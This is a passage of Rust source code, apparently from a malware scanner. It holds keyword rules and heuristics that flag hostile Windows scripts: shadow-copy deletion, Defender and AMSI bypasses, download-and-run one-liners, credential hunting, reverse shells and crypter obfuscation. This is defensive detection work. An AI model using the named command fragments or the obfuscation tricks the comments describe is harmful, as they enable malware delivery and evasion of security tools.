//! Static behaviour rules for scripts and shortcuts (.ps1 .bat .cmd .vbs .js .hta .wsf .lnk ...): the patterns
//! commodity malware and ransomware droppers use. Encoded PowerShell (-EncodedCommand / FromBase64String) is
//! decoded and checked too, so the obfuscation layer doesn't hide the payload.

pub const SCRIPT_EXT: &[&str] = &[".ps1", ".psm1", ".bat", ".cmd", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".hta", ".lnk", ".url", ".scr"];

/// (rule name, is threat, all of these must appear) — matched on lowercased text.
const RULES: &[(&str, bool, &[&str])] = &[
    ("Deletes shadow copies (ransomware)", true, &["vssadmin", "delete", "shadows"]),
    ("Deletes shadow copies (ransomware)", true, &["shadowcopy", "delete"]),
    ("Disables Windows recovery (ransomware)", true, &["bcdedit", "recoveryenabled", "no"]),
    ("Turns off Microsoft Defender", true, &["set-mppreference", "disablerealtimemonitoring"]),
    ("Adds a Microsoft Defender exclusion", true, &["add-mppreference", "exclusion"]),
    ("AMSI bypass", true, &["amsiutils", "amsiinitfailed"]),
    ("AMSI bypass", true, &["amsiscanbuffer", "virtualprotect"]),
    ("Downloads and runs code", true, &["downloadstring", "iex"]),
    ("Downloads and runs code", true, &["downloadstring", "invoke-expression"]),
    ("Downloads and runs code", false, &["downloadfile", "start-process"]),
    ("Downloads and runs code", false, &["invoke-webrequest", "start-process"]),
    // ClickFix's `iex(irm url)`; only suspicious: scoop, bun and uv install the same way
    ("Downloads and runs code", false, &["iex", "irm http"]),
    ("Downloads and runs code", false, &["iex", "(irm "]),
    // piped, not merely nearby: editors' PowerShell alias lists hold "iex ... irm ise iwmi iwr"
    ("Downloads and runs code", false, &["| iex", "iwr "]),
    ("Downloads and runs code", false, &["| iex", "irm "]),
    ("Downloads and runs code", false, &["invoke-expression", "invoke-restmethod"]),
    ("Downloads and runs code", false, &["iex ", "invoke-restmethod"]),
    // [ScriptBlock]::Create(<downloaded text>): Invoke-Expression without the word
    ("Downloads and runs code", true, &["downloadstring", "scriptblock]::create"]),
    ("Downloads and runs code", false, &["invoke-webrequest", "scriptblock]::create"]),
    ("Downloads and runs code", false, &["invoke-restmethod", "scriptblock]::create"]),
    ("Downloads and runs code", false, &["iwr ", "scriptblock]::create"]),
    ("Downloads and runs code", false, &["irm ", "scriptblock]::create"]),
    // the command hides in a DNS TXT record (ClickFix variants): no web request to spot
    ("Runs a command fetched from DNS", false, &["-type txt", "iex"]),
    ("Runs a command fetched from DNS", false, &["nslookup", "=txt", "iex"]),
    ("Downloads and runs code", false, &["bitsadmin", "/transfer"]),
    ("Downloads and runs code", false, &["certutil", "-urlcache"]),
    ("Runs a remote script with mshta", true, &["mshta", "http"]),
    ("Runs a remote script with regsvr32", true, &["regsvr32", "/i:http"]),
    ("Hidden PowerShell window", false, &["powershell", "-w", "hidden"]),
    ("Hidden PowerShell window", false, &["powershell", "windowstyle", "hidden"]),
    ("Clears Windows event logs", true, &["wevtutil", " cl "]),
    // shortcuts that `call \\host@SSL\webdav\x.cmd`: the code lives on the attacker's server
    ("Runs a file from a remote WebDAV share", true, &["call ", "@ssl\\"]),
    ("Runs a file from a remote WebDAV share", true, &["start ", "@ssl\\"]),
    ("Runs commands through ssh", false, &["permitlocalcommand=yes", "localcommand="]),
    // written as a command: VS Code holds the regex /conhost\.exe.+--headless/ to spot its own processes
    ("Runs a hidden console", false, &["conhost --headless"]),
    ("Runs a hidden console", false, &["conhost.exe --headless"]),
    ("Runs a hidden console", false, &["conhost.exe\" --headless"]),
    ("Downloads and runs code", false, &["iwr ", "saps "]),
    ("Downloads and runs code", false, &["iwr ", "start-process"]),
    ("Downloads and runs code", false, &["curl", " -o ", ".exe", "start "]),
    // the classic VBScript downloader: fetch, save, run
    ("Downloads and runs code", false, &["xmlhttp", "adodb.stream", ".run"]),
    // $a='iex'; .$a(...): Invoke-Expression kept in a variable so no scanner sees it called
    ("Hides Invoke-Expression in a variable", false, &["='iex'"]),
    ("Hides Invoke-Expression in a variable", false, &["= 'iex'"]),
    // `type nul > x:Zone.Identifier` wipes the downloaded-from-internet mark so Windows stops warning
    ("Removes the downloaded-from-internet mark", false, &[":zone.identifier", "type nul"]),
    // msxml's bin.base64 decoder + ADODB.Stream: a program hidden as text, written back to disk
    ("Writes a file hidden in base64", false, &["bin.base64", "adodb.stream"]),
    // hands-on intruders sweep disks for password vaults and SSH/RDP manager files before taking them
    ("Hunts for saved passwords and keys", false, &["*.kdbx"]),
    ("Hunts for saved passwords and keys", false, &["*.ppk"]),
    ("Hunts for saved passwords and keys", false, &["confcons.xml"]),
    ("Reads all saved Windows passwords", false, &["advapi32", "credenumerate"]),
    // ChromeLoader & co.: a task or shortcut starts the browser with an extension that is in no store
    ("Starts the browser with a hidden extension", false, &["--load-extension"]),
    // Get-Command finds Invoke-Expression by a wildcard, so its name is never written
    ("Hides Invoke-Expression behind a wildcard", false, &["gcm i*"]),
    ("Hides Invoke-Expression behind a wildcard", false, &["get-command i*"]),
    ("Loads a hidden program into memory", false, &["assembly]::'load'"]),
    ("Loads a downloaded program into memory", false, &["downloaddata", "::load("]),
    // the class name in front of FromBase64String is itself decoded at run time
    ("Hides the names of what it calls", false, &["-as [type])::frombase64string"]),
    ("Runs code it decodes at run time", false, &["frombase64string", "-bxor"]),
    // a function type built on the fly: how scripts call Windows functions to start shellcode
    ("Calls Windows functions from memory", false, &["multicastdelegate", "definetype"]),
    // runs what the server sends and returns the output
    ("Takes commands from another computer", false, &["iex", "2>&1", "out-string"]),
    ("Takes commands from another computer", false, &["invoke-expression", "2>&1", "out-string"]),
    ("Runs code kept in another file", false, &["iex([io.file]", "bypass"]),
    ("Runs itself again as a hidden script", false, &["wscript", "//e:jscript", "//b"]),
    ("Installs a remote-control program", false, &["screenconnect.clientsetup", "http"]),
];

/// A web address that is a bare public IP: real downloads have names, throwaway malware servers often don't.
pub(crate) fn bare_ip(t: &str) -> bool {
    t.match_indices("://").any(|(i, _)| {
        let host: String = t[i + 3..].chars().take_while(|c| c.is_ascii_digit() || *c == '.').collect();
        host.parse::<std::net::Ipv4Addr>().is_ok_and(|ip| !(ip.is_private() || ip.is_loopback() || ip.is_link_local()
            || ip.is_unspecified() || ip.is_documentation() || ip.octets()[0] >= 224))
    })
}

pub(crate) fn base64(s: &str) -> Option<Vec<u8>> {
    let val = |c: u8| match c {
        b'A'..=b'Z' => Some(c - b'A'), b'a'..=b'z' => Some(c - b'a' + 26), b'0'..=b'9' => Some(c - b'0' + 52),
        b'+' => Some(62), b'/' => Some(63), _ => None,
    };
    let (mut out, mut acc, mut bits) = (vec![], 0u32, 0);
    for c in s.bytes().take_while(|&c| c != b'=') {
        acc = acc << 6 | val(c)? as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
        }
    }
    Some(out)
}

/// Text view of a script: UTF-16 (.lnk, some .ps1) becomes plain by dropping NUL bytes; lowercased.
fn text(data: &[u8]) -> String {
    data.iter().filter(|&&b| b != 0).map(|&b| (b as char).to_ascii_lowercase()).collect()
}

/// Undoes the cheap tricks that break up keywords: PowerShell backticks (Do`wnl`oad), cmd carets (p^ower^shell)
/// and string concatenation ('Down'+'loadString', "Down" + "loadString").
fn deobfuscate(t: &str) -> String {
    let mut out = t.replace(['`', '^'], "");
    for q in ['\'', '"'] {
        for glue in ["+", " +", "+ ", " + "] {
            out = out.replace(&format!("{q}{glue}{q}"), "");
        }
    }
    // PowerShell's empty quotes inside a word: iw''r, s''ap''s
    let b = out.as_bytes();
    let keep: Vec<u8> = (0..b.len()).filter(|&i| {
        let empty_pair_at = |j: usize| b[j] == b'\'' && b.get(j + 1) == Some(&b'\'')
            && j > 0 && b[j - 1].is_ascii_alphabetic() && b.get(j + 2).is_some_and(|c| c.is_ascii_alphabetic());
        !(empty_pair_at(i) || (i > 0 && empty_pair_at(i - 1)))
    }).map(|i| b[i]).collect();
    String::from_utf8(keep).unwrap_or(out)
}

/// A batch file as cmd would run it: `set` lines replayed in order and %name% / %name:~start,len% expanded
/// (undefined names are empty in a batch file). Puts back commands that crypters split over many variables or
/// spell one picked letter at a time.
pub fn batch_expand(data: &[u8]) -> Vec<u8> {
    const ENV: &[&str] = &["temp", "tmp", "appdata", "localappdata", "userprofile", "systemroot", "windir", "programdata",
        "public", "comspec", "username", "random", "path", "programfiles", "cd", "date", "time", "systemdrive", "homedrive"];
    let src: String = data.iter().take(8 << 20).filter(|&&b| b != 0).map(|&b| b as char).collect();
    let mut vars: std::collections::HashMap<String, Vec<char>> = std::collections::HashMap::new();
    let mut out = String::new();
    for line in src.lines() {
        let c: Vec<char> = line.chars().collect();
        let (mut i, mut l) = (0, String::new());
        while i < c.len() {
            if c[i] != '%' {
                l.push(c[i]);
                i += 1;
                continue;
            }
            match c.get(i + 1) {
                Some('%') => { l.push('%'); i += 2; continue }
                Some(d) if d.is_ascii_digit() || *d == '~' || *d == '*' => { l.push('%'); l.push(*d); i += 2; continue }
                _ => {}
            }
            let Some(end) = c[i + 1..].iter().take(80).position(|&x| x == '%').map(|p| i + 1 + p) else { l.push('%'); i += 1; continue };
            let token: String = c[i + 1..end].iter().collect::<String>().to_lowercase();
            if token.is_empty() || token.contains(char::is_whitespace) {
                l.push('%');
                i += 1;
                continue;
            }
            let (name, pick) = match token.split_once(":~") {
                Some((n, r)) => (n.to_string(), Some(r.to_string())),
                None => (token, None),
            };
            match (vars.get(&name), pick) {
                (Some(v), None) => l.extend(v.iter()),
                (Some(v), Some(r)) => {
                    let mut p = r.split(',').map(|x| x.trim().parse::<usize>().ok());
                    if let Some(Some(start)) = p.next() {
                        let len = p.next().flatten().unwrap_or(v.len());
                        l.extend(v.iter().skip(start).take(len));
                    }
                }
                (None, _) if ENV.contains(&name.as_str()) => { l.push('%'); l.push_str(&name); l.push('%') }
                (None, _) => {}
            }
            i = end + 1;
        }
        // set NAME=value / set "NAME=value" at the start of a command (not set /a or set /p)
        let cmd = l.trim_start_matches(|ch: char| ch.is_whitespace() || ch == '@' || ch == '(');
        if cmd.get(..4).is_some_and(|p| p.eq_ignore_ascii_case("set ")) && !cmd[4..].trim_start().starts_with('/') {
            let body = cmd[4..].trim_start();
            let quoted = body.starts_with('"');
            let body = if quoted { body[1..].rsplit_once('"').map_or(&body[1..], |(b, _)| b) } else { body };
            if let Some((n, v)) = body.split_once('=') {
                vars.insert(n.trim().to_lowercase(), v.chars().collect());
            }
        }
        out.push_str(&l);
        out.push('\n');
        if out.len() > 16 << 20 {
            break;
        }
    }
    out.into_bytes()
}

/// What VBScript, HTA and batch crypters leave behind and hand-written scripts do not.
pub fn tricks(data: &[u8], ext: &str) -> Vec<String> {
    let raw: String = data.iter().filter(|&&b| b != 0).map(|&b| b as char).collect();
    let t = deobfuscate(&raw.to_ascii_lowercase());
    let (mut runs_decoded, mut generated) = (false, false);
    if matches!(ext, ".vbs" | ".vbe" | ".wsf" | ".hta") {
        let lines: Vec<&str> = t.lines().map(str::trim_start).collect();
        let execute = lines.iter().any(|l| (l.starts_with("execute ") || l.starts_with("executeglobal ")) && !l.contains(".readall"));
        // Chr(116+k), Chr(a Xor b): characters computed, not written
        let chr_math = t.match_indices("chr(").any(|(i, _)| {
            let arg: String = t[i + 4..].chars().take_while(|&c| c != ')' && c != '\n').take(60).collect();
            arg.contains('+') || arg.contains(" xor ") || arg.contains('-')
        });
        // the rest of the line, not up to the first ")": Chr(CLng("&H" & Mid(a, i, 2)) Xor Asc(...))
        let chr_xor = t.match_indices("chr(").any(|(i, _)| t[i + 4..].chars().take_while(|&c| c != '\n').take(60).collect::<String>().contains(" xor "));
        // CreateObject(decode("...")): the object's name never appears in the file
        let hidden_object = t.match_indices("createobject(").any(|(i, _)| {
            let rest = &t[i + 13..];
            let name = rest.chars().take_while(|c| c.is_ascii_alphanumeric() || *c == '_').count();
            name > 0 && rest[name..].starts_with('(')
        });
        let reversed = t.contains("strreverse(") && t.contains(".run");
        // x = x & "...": a script assembled line by line (GuLoader/Remcos build their PowerShell this way)
        let built = lines.iter().filter(|l| {
            let Some((name, rest)) = l.split_once(" = ") else { return false };
            !name.is_empty() && !name.contains(' ') && [" & \"", " + \""].iter().any(|g| rest.starts_with(&format!("{name}{g}")))
        }).count();
        // "Execute" & "Global": the keyword itself split so no scanner sees it
        let split_execute = t.contains("\"execute\" & \"global\"") || t.contains("\"execute\"&\"global\"");
        // reads its own file and executes what it decodes from it (the payload hides in comments or after the code)
        let reads_itself = t.contains("scriptfullname") && t.contains("scripting.filesystemobject");
        runs_decoded = (execute && (chr_math || reversed || built >= 15 || reads_itself)) || chr_xor || hidden_object || reversed || split_execute;
        // crypter-made names: Dim TempTarget4049, FlatQueue9477 — every one CamelCase words plus digits
        let names: Vec<&str> = raw.lines().map(str::trim_start).filter(|l| l.get(..4).is_some_and(|p| p.eq_ignore_ascii_case("dim ")))
            .flat_map(|l| l[4..].split(',')).map(|n| n.trim().split(['(', ' ', ':']).next().unwrap_or("")).filter(|n| !n.is_empty()).collect();
        let made = names.iter().filter(|n| {
            let word = n.trim_end_matches(|c: char| c.is_ascii_digit());
            let digits = n.len() - word.len();
            let word = word.strip_prefix('q').unwrap_or(word); // qFirstHeader3434: the same crypter, a later version
            (2..=5).contains(&digits) && word.chars().filter(char::is_ascii_uppercase).count() >= 2
                && word.starts_with(|c: char| c.is_ascii_uppercase()) && word.chars().all(|c| c.is_ascii_alphabetic())
        }).count();
        // CReaTeObjECT, opEN, FaLSe: keywords in random case, which only a generator writes
        let low = raw.to_ascii_lowercase();
        let random_case = ["createobject", "wscript.shell", "open", "send", "false", "true", "run", "responsetext"].iter()
            // whole words only: "IsEnd" or "ReOpenMode" in an .msi's string table aren't keywords
            .flat_map(|k| low.match_indices(k).filter(|(i, _)| {
                let word = |c: Option<&u8>| c.is_some_and(|c| c.is_ascii_alphanumeric() || *c == b'_');
                !word(low.as_bytes().get(i.wrapping_sub(1))) && !word(low.as_bytes().get(i + k.len()))
            }).map(|(i, _)| &raw[i..i + k.len()]).collect::<Vec<_>>())
            .filter(|w| {
                let canonical = |s: &str| ["CreateObject", "WScript.Shell", "Open", "Send", "False", "True", "Run", "ResponseText"].contains(&s);
                *w != w.to_ascii_lowercase() && *w != w.to_ascii_uppercase() && !canonical(w)
            }).count();
        generated = (made >= 15 && made * 10 >= names.len() * 7) || random_case >= 5
            || t.contains("string[\"fromcharcode\"]") || t.contains("string['fromcharcode']");
    }
    if matches!(ext, ".bat" | ".cmd") {
        // words chopped by variables: el%hxy4o%3%ro4zw%2 — set pieces glued back together at run time
        let b = t.as_bytes();
        let chopped = t.match_indices('%').filter(|&(i, _)| {
            i > 0 && b[i - 1].is_ascii_alphanumeric() && {
                let n = b[i + 1..].iter().take_while(|c| c.is_ascii_alphanumeric()).count();
                n >= 3 && b.get(i + 1 + n) == Some(&b'%') && b.get(i + 2 + n).is_some_and(|c| c.is_ascii_alphanumeric())
            }
        }).count();
        // a UTF-16 byte-order mark (raw or re-encoded as UTF-8) makes editors show gibberish; cmd skips it and runs the rest
        let bom = data.starts_with(&[0xff, 0xfe]) || data.starts_with(&[0xc3, 0xbf, 0xc3, 0xbe]);
        // %alphabet:~12,1% one letter at a time
        let picked = t.matches(":~").count();
        // @EcHo oFf, If, sEt: commands in random case
        let random_case = raw.lines().filter_map(|l| l.trim_start_matches(['@', ' ', '\t', '(']).split([' ', '.', '/', '(']).next())
            .filter(|w| ["echo", "set", "goto", "start", "call", "copy", "exit", "setlocal", "for"].contains(&w.to_ascii_lowercase().as_str())
                && w[1..].contains(|c: char| c.is_ascii_uppercase()) && w.contains(|c: char| c.is_ascii_lowercase()) && *w != "SetLocal").count();
        generated = chopped >= 100 || bom || picked >= 60 || random_case >= 5;
    }
    let mut out = vec![];
    // Windows Script Host code, not a web page's: only it reaches the shell and the disk
    let host = ["wscript.", "wscript[", "scripting.filesystemobject", "winmgmts:", "expandenvironmentstrings"].iter().any(|k| t.contains(k));
    let web_type = matches!(ext, ".js" | ".jse");
    // (1806-1747),(-5444+5583),...: numbers written as sums to hide a payload
    let sums = t.split('(').filter(|p| {
        let Some((sum, _)) = p.split_once(')') else { return false };
        sum.strip_prefix('-').unwrap_or(sum).split_once(['+', '-'])
            .is_some_and(|(a, b)| [a, b].iter().all(|n| (1..=6).contains(&n.len()) && n.bytes().all(|c| c.is_ascii_digit())))
    }).count();
    generated |= sums >= 30 && (host || !web_type) && ext != ".py"; // Python tools number their classes and lines like that
    if ext == ".hta" || (web_type && host) {
        // obfuscator.io's loop that shuffles its table of strings, and payloads in one line of 100 KB
        generated |= (t.contains("while(!![])") && t.contains("parseint(")) 
            || (["activexobject(", "createobject(\"", "createobject('"].iter().any(|k| t.contains(k)) && t.lines().any(|l| l.len() > 100_000));
    }
    if web_type {
        // String['\x66ro...'] again and again: even the plainest names are hidden, WScript's too
        generated |= t.matches("string['\\x").count() + t.matches("string[\"\\x").count() >= 30;
        // a program written as one endless list of numbers, or as characters no editor can show, and the code to unpack it
        let share = |f: fn(&u8) -> bool| data.iter().filter(|b| f(b)).count() * 10 / data.len().max(1);
        runs_decoded |= data.len() > 100_000 && !t.contains("document") && !t.contains("module.exports") && t.contains("fromcharcode")
            && share(|b| b.is_ascii_digit() || b", \r\n".contains(b)) >= 9;
        runs_decoded |= data.len() > 50_000 && host && t.contains("activexobject") && share(|b| *b >= 128) >= 4;
        // asks Windows what PC this is (a test machine?) and only then evaluates its real code
        runs_decoded |= ["activexobject", "winmgmts", "win32_processor", "eval"].iter().all(|k| t.contains(k));
        // a small Node.js file that is mostly one packed line, which it unpacks and starts
        runs_decoded |= data.len() < 65_536 && ["child_process", "base64"].iter().all(|k| t.contains(k)) && ["gunzip", "inflate", "unzip"].iter().any(|k| t.contains(k))
            && t.lines().any(|l| l.len() >= 4000 && l.len() * 10 >= t.len() * 4);
        generated |= ["child_process", "process.env"].iter().all(|k| t.contains(k)) && t.matches("_0x").count() >= 2000;
        // obfuscator.io without its usual names: its table of strings is put in order by endless parseInt sums
        generated |= data.len() < 65_536 && t.matches("parseint(").count() >= 60;
        // most of the file is lines of quoted text without a space, and a little code that decodes them
        // (fonts and modules packed into web pages and libraries look alike, but name what they belong to)
        let packed: usize = raw.lines().map(|l| l.trim().trim_end_matches([',', ';', '+', ' ', ')', ']']).trim_start_matches(['(', '[', ' ']))
            .filter(|l| l.len() >= 60 && l.starts_with(['"', '\'']) && l.ends_with(['"', '\'']) && !l.contains(' ')).map(str::len).sum();
        runs_decoded |= raw.len() > 30_000 && packed * 2 > raw.len() && t.contains("charcodeat")
            && !["exports", "document", "window", "define(", "export "].iter().any(|k| t.contains(k));
        if host && data.len() < 50_000 && ["adodb.stream", "-windowstyle", "downloadfile"].iter().all(|k| t.contains(k)) {
            out.push("Suspicious script: Downloads and runs code".to_string());
        }
        if host && ["expandenvironmentstrings", "createtextfile", "copyfile", ".run"].iter().all(|k| t.contains(k)) {
            out.push("Suspicious script: Copies itself and starts programs".to_string());
        }
        // the whole file is one line that unpacks and runs itself, and nothing in it belongs to a web page or a module
        let long = t.lines().map(str::len).max().unwrap_or(0);
        let all = |words: &[&str]| words.iter().all(|k| t.contains(k));
        if long * 10 >= t.len() * 9 && t.len() > 4000 {
            let bare = !["exports", "document", "window", "define(", "export ", "import "].iter().any(|k| t.contains(k));
            let few = t.matches("function").count() <= 5; // a library (zlib.js) has many
            runs_decoded |= bare && ((few && all(&["eval(", "fromcharcode"])) || (data.len() < 65_536 && ((few && all(&["eval(", "atob("])) || all(&["while(!![])", "parseint("]))));
            generated |= data.len() < 65_536 && all(&["eval(", "require(", "charcodeat"]) && raw.matches("\\x").count() + raw.matches("\\u").count() >= 500;
        }
        // a Windows script swollen with junk around the code it decodes, or carrying a whole program as text
        runs_decoded |= host && ((data.len() > 200_000 && t.matches("function").count() < 100 && all(&["eval(", "fromcharcode", "charcodeat"])) || (long > 100_000 && all(&["activexobject", "nodetypedvalue"])));
        if host && all(&["-windowstyle", "hidden", "-nop"]) {
            out.push("Suspicious script: Starts a program with a hidden window".to_string());
        }
        // every letter written as \u0041
        let coded = raw.matches("\\u00").count();
        generated |= coded >= 1000 && coded * 6 * 10 >= raw.len() * 4;
        // signed like a Windows script, or mostly comments of made-up words, around code that starts something
        let starts = ["getobject(", "activexobject"].iter().any(|k| t.contains(k));
        let comments: usize = raw.lines().filter(|l| l.trim_start().starts_with("//") && !l.contains("sourceMappingURL")).map(str::len).sum();
        generated |= !t.contains("document") && !t.contains("module.exports")
            && ((t.contains("// sig // begin signature block") && t.contains("getobject("))
                || (raw.len() > 30_000 && comments * 2 > raw.len() && (starts || t.contains("eval("))));
        if data.len() < 8192 && ["child_process", "curl", "http", ".exe"].iter().all(|k| t.contains(k)) {
            out.push("Suspicious script: Downloads and runs code (Node.js)".to_string());
        }
        // a Node.js dropper: fetches a file, saves it and sets up a task that starts it
        if data.len() < 200_000 && ["require(", "child_process", "writefile", "schtasks", "/create"].iter().all(|k| t.contains(k))
            && ["curl", "https.get", "http.get", "fetch("].iter().any(|k| t.contains(k)) {
            out.push("Suspicious script: Downloads a file and sets up a task (Node.js)".to_string());
        }
    }
    if web_type || ext == ".hta" {
        // ActiveXObject(names[0]): the object's name comes from a decoded list
        runs_decoded |= t.match_indices("activexobject(").any(|(i, k)| {
            let rest = &t.as_bytes()[i + k.len()..];
            let name = rest.iter().take_while(|c| c.is_ascii_alphanumeric() || **c == b'_' || **c == b'$').count();
            // or from a decoder fed with numbers: ActiveXObject(f([12,34],5,6)); such a script hides the name WScript too
            let list = rest.get(name..).unwrap_or_default();
            let list = list.strip_prefix(b"([").or(list.strip_prefix(b"[").filter(|_| host));
            name > 0 && list.and_then(|l| l.first()).is_some_and(u8::is_ascii_digit)
        });
    }
    // a payload cut into hundreds of lines of exactly the same length
    let even = |code: &str, at_least: usize, width: usize| {
        let mut count = std::collections::HashMap::<usize, usize>::new();
        let lines = code.lines().map(|l| l.trim().len()).filter(|&n| n > 0).map(|n| *count.entry(n).and_modify(|c| *c += 1).or_insert(1)).count();
        count.iter().any(|(&n, &c)| n >= width && c >= at_least && c * 10 >= lines * 8)
    };
    runs_decoded |= (matches!(ext, ".hta" | ".vbs" | ".vbe") || (web_type && host)) && ["createobject(", "activexobject("].iter().any(|k| t.contains(k)) && even(&t, 200, 40);
    runs_decoded |= ext == ".ps1" && even(raw.split("# SIG # Begin").next().unwrap_or(""), 30, 200);
    let shell_script = matches!(ext, ".vbs" | ".vbe" | ".wsf" | ".js" | ".jse") && t.contains("wscript.shell") && [".run", ".exec"].iter().any(|k| t.contains(k));
    // the hidden program or script as one endless text without a space, most of the file (an .msi's string table has spaces)
    let longest = t.split(|c: char| c == '"' || c.is_whitespace()).map(str::len).max().unwrap_or(0);
    runs_decoded |= matches!(ext, ".vbs" | ".vbe") && t.contains("createobject(") && longest >= 8000 && longest * 2 > t.len();
    // PowerShell code inside a Windows script, decrypting or started without its profile
    runs_decoded |= web_type && host && t.contains("new-object") && (t.contains("-bxor") || (t.contains("-nop") && t.contains("iex")));
    // small: big clean bundles mention all of these words somewhere (winrm.vbs, VS Code)
    if shell_script && t.len() < 20_000 && t.contains("curl ") && t.contains("http") {
        out.push("Suspicious script: Downloads and runs code".to_string());
    }
    if shell_script && t.len() < 20_000 && ["schtasks", "/create", "powershell", "bypass"].iter().all(|k| t.contains(k)) {
        out.push("Suspicious script: Sets up a task that starts PowerShell".to_string());
    }
    // x += "12,34,": the hidden program appended line by line as numbers
    runs_decoded |= (web_type || ext == ".hta") && t.contains("activexobject(") && t.lines().filter(|l| {
        l.split_once("+= \"").is_some_and(|(_, v)| v.starts_with(|c: char| c.is_ascii_digit()) && v.contains(','))
    }).count() >= 50;
    // a tiny .hta that only starts something and closes its own window or moves it off the screen
    if ext == ".hta" && t.len() < 8192 && (t.contains("createobject(") || t.contains("activexobject("))
        && ["close(", "moveto(", "msiexec"].iter().any(|k| t.contains(k))
        && ["xmlhttp", ".exec", ".run", "shellexecute"].iter().any(|k| t.contains(k)) {
        out.push("Suspicious script: Runs something and closes its window".to_string());
    }
    if (web_type && host || matches!(ext, ".bat" | ".cmd")) && t.contains("win32_processstartup") {
        out.push("Suspicious script: Starts a program with a hidden window".to_string());
    }
    if matches!(ext, ".bat" | ".cmd") && (t.contains("executeglobal")
        || (t.len() < 4000 && ["currentversion\\run", "msiexec", "http"].iter().all(|k| t.contains(k)))) {
        out.push("Suspicious script: Sets up code that runs later".to_string());
    }
    // PowerShell that decrypts something, started from a batch file
    runs_decoded |= matches!(ext, ".bat" | ".cmd") && t.contains("powershell") && t.contains("-bxor");
    if matches!(ext, ".bat" | ".cmd") && t.len() < 600 && t.contains("\\users\\public\\") && t.contains(".exe") {
        out.push("Suspicious script: Starts a program from the Public folder".to_string());
    }
    if ext == ".vbs" && t.len() < 5000 && ["win32_process", "\\users\\public", ".deletefile"].iter().all(|k| t.contains(k)) {
        out.push("Suspicious script: Starts a program and deletes its traces".to_string());
    }
    if matches!(ext, ".vbs" | ".vbe") && t.len() < 20_000 && ["xmlhttp", "powershell", "bypass", ".run"].iter().all(|k| t.contains(k)) {
        out.push("Suspicious script: Downloads and runs code".to_string());
    }
    // a short script that fetches a program and starts it
    if matches!(ext, ".bat" | ".cmd" | ".ps1") && t.len() < 2000 && t.contains("http") && t.contains(".exe")
        && ((t.contains("curl") && t.lines().any(|l| l.split(['&', ';']).any(|c| c.trim_start().starts_with("start ")))
                && ["%appdata%", "%temp%", "%localappdata%", "%public%", "$env:"].iter().any(|k| t.contains(k)))
            || (t.contains("httpwebrequest") && t.contains("getresponsestream"))) {
        out.push("Suspicious script: Downloads and runs code".to_string());
    }
    // a reverse shell: what comes in over the network goes to the command line
    if ext == ".py" && t.len() < 200_000 && ["socket.socket(", ".connect(", ".recv(", "subprocess", "shell=true", "gethostname"].iter().all(|k| t.contains(k)) {
        out.push("Suspicious script: Takes commands from another computer".to_string());
    }
    if ext == ".ps1" {
        if t.len() < 20_000 && ["downloaddata", "reflection.assembly]::load("].iter().all(|k| t.contains(k)) {
            out.push("Suspicious script: Loads a downloaded program into memory".to_string());
        }
        if t.len() < 20_000 && [".downloadfile(", "start-process", ".exe", "hidden"].iter().all(|k| t.contains(k)) {
            out.push("Suspicious script: Downloads and runs code".to_string());
        }
        runs_decoded |= t.len() < 50_000 && ["downloaddata", "-bxor", "invoke("].iter().all(|k| t.contains(k));
        // decrypts a program and starts it in memory, by .NET or by Windows' own functions
        runs_decoded |= ["add-type", "dllimport", "virtualalloc", "-bxor"].iter().all(|k| t.contains(k)) || ["::load(", "getbytes", "-bxor"].iter().all(|k| t.contains(k));
        runs_decoded |= t.len() < 20_000 && ["getmethod(", "invoke(", "[char]"].iter().all(|k| t.contains(k)) && ["::load(", "downloadstring"].iter().any(|k| t.contains(k));
        // a bare network connection whose bytes become a program or a command
        if t.len() < 20_000 && ["tcpclient", "getstream", ".exe"].iter().all(|k| t.contains(k)) && ["memorystream", "getbytes"].iter().any(|k| t.contains(k)) {
            out.push("Suspicious script: Takes commands from another computer".to_string());
        }
        // most of the script is encoded text, the rest decodes and runs it (a signature at the end is base64 too)
        let code = raw.split("# SIG # Begin").next().unwrap_or("");
        let blob: usize = code.split(|c: char| !(c.is_ascii_alphanumeric() || "+/=".contains(c))).map(str::len).filter(|&n| n >= 60).sum();
        let runs = ["-bxor", "scriptblock", "iex", "invoke-expression", "::load("].iter().any(|k| t.contains(k)) || code.contains("H4sI");
        runs_decoded |= blob > 1000 && blob * 2 > code.len() && runs;
        // a short downloader that keeps its address or command in base64
        runs_decoded |= blob > 500 && code.len() < 8192 && t.contains("frombase64string") && t.contains("invoke-webrequest");
        generated |= t.matches("-bxor").count() >= 100; // every string has its own decoder
    }
    if matches!(ext, ".bat" | ".cmd") {
        // echo <base64> >> file, line after line: a program typed out as text
        let typed = t.lines().filter_map(|l| l.trim_start().trim_start_matches(['(', '@', '>']).strip_prefix("echo "))
            .filter(|l| l.bytes().take_while(|c| c.is_ascii_alphanumeric() || b"+/=".contains(c)).count() >= 60).count();
        if typed >= 50 {
            out.push("Suspicious script: Writes a file hidden in base64".to_string());
        }
        generated |= t.contains("if %~z0 lss "); // stops when a sandbox cut the file short
    }
    let fetches = ["curl", "wget", "iwr ", "irm ", "invoke-webrequest", "invoke-restmethod", "webclient", "xmlhttp", "winhttp",
        "bitsadmin", "-urlcache", "start-bitstransfer", "mshta", "msiexec", "webrequest", "httpclient", "net.sockets"];
    // .pyc: Python's own network tests are full of such addresses
    if (host || !web_type) && !matches!(ext, ".py" | ".pyc") && bare_ip(&t) && fetches.iter().any(|k| t.contains(k)) {
        out.push("Suspicious script: Connects to a server that has only a number, no name".to_string());
    }
    // the classic downloader, however far apart its lines are
    let downloader = matches!(ext, ".vbs" | ".js" | ".jse" | ".wsf" | ".hta") && (t.contains("xmlhttp") || t.contains("winhttprequest"))
        && t.contains("adodb.stream") && t.contains(".savetofile") && [".run", ".exec", "shellexecute"].iter().any(|k| t.contains(k));
    if downloader {
        out.push("Suspicious script: Downloads and runs code".to_string());
    }
    // Windows Script Host JavaScript (not a web page's): only it reaches the shell, the disk and the network
    if matches!(ext, ".js" | ".jse" | ".wsf" | ".hta") && ["activexobject", "wscript.", "executionpolicy"].iter().any(|k| t.contains(k)) {
        // CreateObject(String.fromCharCode(0x57, ...)): the object's name never appears in the file
        runs_decoded |= ["createobject(string.fromcharcode", "activexobject(string.fromcharcode"].iter().any(|k| t.contains(k));
        // x = x + "...": PowerShell assembled line by line, then eval'd (GuLoader/Formbook/Remcos JS droppers)
        let built = t.lines().map(str::trim_start).filter(|l| {
            let Some((name, rest)) = l.split_once(" = ") else { return false };
            !name.is_empty() && !name.contains(' ') && rest.starts_with(&format!("{name} + \""))
        }).count();
